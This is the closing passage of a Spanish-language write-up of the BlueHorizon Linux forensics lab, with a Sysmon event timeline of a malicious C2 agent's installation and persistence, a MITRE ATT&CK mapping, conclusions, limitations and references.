|---|---|---|
|18:08:52|Solicitud de descarga del archivo comprimido|Sysmon|
|18:12:39|Inspección del contenido del archivo|Sysmon|
|18:12:39|Ejecución del comando de extracción|Sysmon|
|18:18:42|Ejecución de `Install.sh`|Sysmon|
|18:18:44|Creación del directorio oculto|Sysmon|
|18:18:44|Copia del agente malicioso|Sysmon|
|18:18:44|Asignación de permisos de ejecución|Sysmon|
|18:18:44|Intento de instalación de tareas programadas|Sysmon|
|18:18:44|Ejecución del agente C2|Sysmon|
|18:18:46|Intento de eliminación del historial|Sysmon|
|18:20:48|Consulta de tareas programadas por root|Sysmon|
|18:32:31|Enumeración de usuarios locales|Sysmon y Auditd|
|18:33:34–18:36:31|Enumeración de procesos|Sysmon|
## Clasificación MITRE ATT&CK

| Técnica | Comportamiento observado |
|---|---|
| [T1059.004 — Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Ejecución de scripts e intérpretes. |
| [T1053.003 — Cron](https://attack.mitre.org/techniques/T1053/003/) | Lanzamientos recurrentes del agente. |
| [T1070.003 — Clear Command History](https://attack.mitre.org/techniques/T1070/003/) | Intento de manipulación del historial. |
| [T1087.001 — Local Account Discovery](https://attack.mitre.org/techniques/T1087/001/) | Enumeración de cuentas locales. |
| [T1057 — Process Discovery](https://attack.mitre.org/techniques/T1057/) | Enumeración de procesos. |

## Conclusiones

Durante la resolución de BlueHorizon conseguimos reconstruir las principales etapas de un incidente de seguridad en un sistema Linux mediante el análisis y la correlación de registros.

La investigación comenzó con el reconocimiento del entorno, la identificación de usuarios y la localización de las fuentes de evidencia disponibles. Posteriormente, mediante los registros de Sysmon, identificamos un agente malicioso, sus parámetros de ejecución y las actividades realizadas después de su inicio.

El análisis retrospectivo permitió identificar la solicitud de descarga de un archivo comprimido, su extracción y la ejecución de un script de instalación. También conseguimos reconstruir las acciones generadas por este último mediante las relaciones entre procesos padre e hijo.

La consulta de los registros de Cron permitió confirmar los lanzamientos recurrentes de una tarea asociada al agente, mientras que Auditd proporcionó una fuente adicional de evidencia para respaldar la enumeración de usuarios locales.

Uno de los aspectos más interesantes del laboratorio fue comprobar que, incluso después de un intento de eliminación del historial de comandos, fue posible reconstruir parte de la actividad mediante herramientas de monitorización independientes.

### Conocimientos adquiridos

- Metodología de análisis forense Linux.

- Identificación de fuentes de evidencia.

- Consulta y filtrado de registros mediante journalctl.

- Interpretación de eventos de Sysmon.

- Análisis de relaciones entre procesos padre e hijo.

- Correlación de eventos mediante PID y GUID.

- Interpretación de registros de Auditd.

- Identificación de mecanismos de persistencia.

- Reconstrucción de líneas temporales.

- Identificación de indicadores de compromiso.

- Clasificación de comportamientos mediante MITRE ATT&CK.

### Limitaciones de la investigación

La investigación se realizó sobre una máquina virtual en ejecución y utilizando una cuenta sin privilegios administrativos.

Estas condiciones limitaron el acceso a determinados archivos de configuración y evidencias del sistema. Tampoco fue posible confirmar la comunicación efectiva con el servidor C2 ni consultar directamente el contenido original de la tarea programada.

Adicionalmente, la plataforma no aceptó la respuesta correspondiente al comando de enumeración de usuarios, pese a que encontramos evidencias coincidentes. El motivo del rechazo permanece sin determinar. No se verificó el contenido del archivo descargado ni se adquirió una imagen forense del disco. La consulta en vivo genera registros nuevos, que deben diferenciarse de la actividad histórica.

### Reflexión final

Este laboratorio demuestra que el análisis forense no consiste únicamente en responder preguntas, sino en reconstruir los acontecimientos y justificar las conclusiones con evidencias. Desde un SOC, resulta especialmente útil centralizar los registros, detectar cambios en tareas programadas y correlacionar procesos mediante GUID y marcas temporales normalizadas.

Para comparar con una investigación de eventos en Windows, sigue con [Santa Logs]({{ '/2026/06/12/TheHackerLabs-SantaLogs.html' | relative_url }}).

### Referencias

- [Sysmon for Linux](https://github.com/microsoft/SysmonForLinux)
- [Manual de journalctl](https://www.freedesktop.org/software/systemd/man/latest/journalctl.html)
- [MITRE ATT&CK](https://attack.mitre.org/)
- [Writeup de BlueHorizon de cd4cwj](https://cd4cwj.net/writeups/bluehorizon.html) — referencia complementaria consultada durante la investigación.
